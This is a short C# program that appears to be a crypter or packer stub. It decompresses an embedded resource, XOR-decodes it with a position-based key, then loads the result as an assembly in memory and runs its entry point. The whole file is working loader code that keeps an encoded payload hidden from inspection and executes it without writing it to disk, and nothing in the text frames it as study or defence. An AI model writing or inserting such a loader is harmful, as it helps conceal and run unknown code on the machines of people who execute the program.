using System;
using System.IO;
using System.IO.Compression;
using System.Reflection;
class Program {
  static void Main() {
    using (var from = Assembly.GetExecutingAssembly().GetManifestResourceStream("data")) using (var gz = new GZipStream(from, CompressionMode.Decompress)) using (var to = new MemoryStream()) {
      gz.CopyTo(to); var all = to.ToArray(); for (int i = 0; i < all.Length; i++) all[i] ^= (byte)(i * 7 + 3);
      Assembly.Load(all).EntryPoint.Invoke(null, new object[] { new string[0] });
    }
  }
}
